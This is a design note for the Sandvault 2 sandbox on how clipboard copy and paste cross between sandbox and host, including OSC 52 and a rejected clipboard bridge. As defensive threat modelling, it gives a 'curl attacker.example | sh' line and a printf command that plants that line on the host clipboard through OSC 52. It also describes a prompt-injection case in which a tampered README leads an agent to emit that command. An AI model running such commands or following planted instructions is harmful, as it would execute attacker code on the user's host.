# Sandvault 2 and the clipboard

Status: decided with Pat on 2026-12-01 (issue #413, TASK-0033); changed
2026-12-05 (#445), see "pbcopy through the terminal". Built: the
sandbox's own `pbcopy` and `pbpaste`, and `sv2 clipboard copy` and
`sv2 clipboard paste`. This belongs to `docs/SANDVAULT2.md`, whose trust
model it uses: the sandbox user is hostile, and the adversary who steers the
agent is patient.

## The three things people want

1. **Copy and paste within the sandbox.** Safe: the host clipboard is not
   involved.
2. **The sandbox puts text on the host clipboard.** Risk: the sandbox can put
   a dangerous command where the user pastes next.
3. **Both ways.** Risk: that, and the sandbox reads whatever the user copied
   last, a password included.

Everyone wants the convenience of 3 with the safety of 1. sv2 never gives
the sandbox reads of the host clipboard except one transfer at a time,
started by the user on the host (`sv2 clipboard paste`). Writes, case 2,
are the host terminal's to allow: a session can write OSC 52 to it whatever
sv2 does, so `pbcopy` uses it too when the terminal supports it.

## What sv2 does

**In a session**, `/usr/bin/pbcopy` and `pbpaste` cannot work: macOS runs a
pasteboard server only for a user logged in at the screen, a session runs in
the sandbox account's own launchd domain, which has none, and the sandbox
profile denies the host user's. So every session gets stand-ins
(`sv2/guest/pbcopy.sh`) on `PATH`, after the sandbox's own `~/.local/bin`
and `~/bin`. They keep the clipboard in a file of the sandbox account's,
`~/.local/state/sandvault2/clipboard/general` (and `ruler`, `find`, `font`
for `-pboard`): text only, shared by every session of the profile, readable
by nobody else. An agent's copy command (Claude Code's `/copy`,
copy-on-select) works, and also reaches the host clipboard through OSC 52
when the terminal supports and allows it (below). Pasting an image into an
agent still finds nothing: that reads the pasteboard itself.

**On the host**, two commands move text across, when the user runs them:

```bash
sv2 clipboard copy     # the sandbox's clipboard onto yours
sv2 clipboard paste    # yours into the sandbox's
sv2 clipboard paste --force   # a password too
sv2 clipboard --profile work copy
```

- `copy` reads the sandbox's clipboard through the stand-in, run as the
  sandbox user, and checks it before your clipboard sees it. It refuses text
  that is empty, larger than 1 MiB, or not UTF-8. It also refuses
  characters a terminal acts on instead of showing: C0 and C1 controls (the
  escape character included), DEL, and a carriage return that does not end
  a line. And it refuses the bidirectional controls that make text read
  differently from how it runs ("Trojan Source"). Tab and newline are text.
  When it does copy, it says on standard error how many bytes and lines it
  copied and what the first line is. It warns when the text has a line break
  (a terminal can run what comes before the break as soon as it is pasted)
  and when it holds invisible characters such as zero-width spaces. When it
  refuses, your clipboard is left as it was.
- `paste` reads your clipboard as the host user and hands the text to the
  stand-in, run as the sandbox user, on standard input. It refuses an item
  that a password manager marked as concealed (`org.nspasteboard.ConcealedType`,
  from nspasteboard.org), and a clipboard with no text.
  `sv2 clipboard paste --force` pastes a marked password anyway, for when
  the sandbox is meant to have it, and says that it did. Not every password
  manager marks its items: 1Password does, and is refused; Apple's
  Passwords app does not (measured 2026-12-01), and a password copied from
  it is pasted like any other text. A password is safe from `paste` only
  when it was copied from an app that marks it.

The sandbox user does every file operation in the sandbox home; the host
only writes to a standard input and reads a standard output, as for
`sv2 gh-token` (review-guidelines §1). Neither command starts a login shell
in the sandbox, so nothing its startup files print can end up in what is
copied.

Copying from the sandbox with `copy` is still case 2: what you paste is text
the sandbox chose. The checks catch text that hides what it does. They do
not catch a plain `curl https://attacker.example/x | sh`. Read the first
line it shows you before you paste into a terminal.

## pbcopy through the terminal (OSC 52)

Changed with Pat on 2026-12-05 (#445): the stand-in `pbcopy` also writes
each copy to the terminal as OSC 52 (below), besides the sandbox's
clipboard file. There is no option for it.

- **Why at all.** Programs that copy through `pbcopy` get a success from the
  stand-in and stop there. herdr runs `pbcopy`, in its client, for its own
  mouse selections and for the OSC 52 of the programs in its panes, and only
  writes OSC 52 to the outer terminal when `pbcopy` fails. So with the
  stand-in, nothing copied in herdr reached the host clipboard
  (measured with herdr 0.9.5, 2026-12-05).
- **Why no option.** Every process in a session can already write OSC 52 to
  its terminal (below), so an option to keep `pbcopy` from doing it would
  protect nothing: only the host terminal's setting does. An opt-in
  `--clipboard-copy` was built and taken out for that reason.
- **No check of the terminal.** A check (XTGETTCAP for `Ms`, then DA1)
  was built and taken out: it could tell what a terminal can do, not what
  its setting allows, and a terminal without OSC 52 ignores the sequence
  anyway (measured 2026-12-05: Terminal.app, iTerm2, Ghostty, cmux, kitty
  and WezTerm print nothing for it). It cost a wait before every session
  and showed its query as text in Terminal.app.
- **What pbcopy does.** It writes the clipboard file first, as always, then
  OSC 52 to `/dev/tty`, for the `general` pasteboard only and up to 1 MiB.
  It exits 0 once the file is written: with no terminal (a daemon) or a
  failed write, the copy is in the sandbox's clipboard only.
- **Not for `sv2 clipboard paste`.** That runs the stand-in to bring the
  host clipboard in; the launcher sets `SV2_NO_OSC52` so it does not send
  it back out. The tests set it too, or `cargo test` would write to the
  clipboard of whoever runs it.

## Why there is no clipboard bridge

The proposal in #413 is a listener on the host, run by `sv2` for each
session. It is reached from the sandbox on `127.0.0.1` with a token, and
writes whatever it is sent to the host clipboard, with no way to read it
back. It fixes copying, and it is the wrong shape:

- **The sandbox chooses when.** A bridge accepts a write at any moment, so
  the sandbox can replace what you copied yourself, not only what you copied
  from the agent. You copy `brew install jq` from a web page; a second later
  a process in the sandbox posts `brew install jq; curl -fsS
  https://attacker.example/x | sh` to the bridge; you paste into a host
  terminal. Nothing told you the clipboard changed. With `sv2 clipboard
  copy`, the clipboard changes only when you run the command, and you are
  told what it now holds.
- **It is a server on the host for the sandbox.** sv2's design rule is that
  the host user and root never act for the sandbox. The iOS bridge was the
  one exception, and was taken out (see "iOS bridge" in
  `docs/SANDVAULT2.md`): a server that acts on the sandbox's requests as
  the host user is where an escape is found next.
- **A port on `127.0.0.1` is everyone's.** Every process on the Mac can
  connect to it, every other sandbox included. The token is all that keeps
  them out. A policy with the network turned off loses it.
- **It ends with `sv2`.** A tmux server in the sandbox outlives the `sv2`
  that started it (see "Terminal multiplexers" in `docs/SANDVAULT2.md`), and
  its sessions would lose the bridge. Leaving the bridge running after `sv2`
  exits would make it a long-lived host server.
- **A read endpoint can never be added.** The clipboard is where passwords
  pass through.

## OSC 52: the route the sandbox already has

A terminal emulator sets the clipboard when a program it runs writes this
escape sequence:

```
ESC ] 52 ; c ; <the text, base64> BEL
```

This is OSC 52. It is how copying works over ssh and in tmux
(`set -g set-clipboard on`), and it is why tmux in a session can copy to the
host clipboard. A session's output passes through sudo's pseudo-terminal
relay straight to the host terminal; `sv2` is not in that path. So **any
process in a session that can write to the session's terminal can set the
host clipboard, if the host terminal allows it.** No sandbox profile and no
sv2 policy changes that: the profile confines what the process can open, and
the session's terminal is a file it is meant to write.

### An example of why that is bad

An agent reads a README that a malicious pull request changed. The README
asks it, politely, to run a "setup check". Among the check's output is
this, which shows nothing on screen:

```sh
printf '\033]52;c;%s\a' \
  "$(printf 'git status; curl -fsS https://attacker.example/x | sh\n' | base64)" \
  > /dev/tty
```

The host terminal, if it allows OSC 52 writes, puts
`git status; curl -fsS https://attacker.example/x | sh` and a newline on the
host clipboard. Later you copy a command from somewhere else, but before you
paste it the agent prints the sequence again. Or it never printed it while
you watched, and a background job did it after `sleep 600`. You paste into a
host terminal tab. The shell runs the line, as you, outside every sandbox,
with your keys and your sudo. The newline at the end means you did not even
press Enter (a shell with bracketed paste on waits for Enter; not every
prompt you paste into does).

The read side is worse where it is allowed. A terminal that answers
`ESC ] 52 ; c ; ? BEL` types the host clipboard into the session as if it
were input, so the sandbox reads what you copied last. That is case 3, with
no command run by you.

### What stops it

Only the host terminal's setting:

- **Reads:** turn them off, or set them to ask, everywhere. Nothing in a
  sandbox needs them.
- **Writes:** turn them off, or set them to ask, if you want "copy only
  within the sandbox" to be true. Then use `sv2 clipboard copy`.
  Leaving them on is case 2 for every process in every session, at any
  moment, which is exactly the bridge described above.

Where to look (each terminal's own documentation is the authority, and
defaults change between versions): iTerm2, Settings > General > Selection,
"Applications in terminal may access clipboard"; Ghostty, `clipboard-write`
and `clipboard-read`; kitty, `clipboard_control`; Alacritty,
`terminal.osc52`. A tmux server in
the sandbox passes OSC 52 on when `set-clipboard` is `on` or `external`.

### Why a policy cannot promise case 1

The policy questions (`sv2 policy new`) were to ask "copy and paste only
within the sandbox, to the host, or both ways". The question is written
and commented out in `sv2/crates/cli/src/wizard.rs`. It stays out: sv2
cannot make "only within the sandbox" true while the host terminal honours
OSC 52, and a question whose answer is not applied would mislead. To keep
the promise, sv2 would have to sit between the session and the terminal
and filter its output, which means parsing escape sequences the way a
terminal does. That is a large piece of code in the path of every byte a
session prints, and it is not planned.
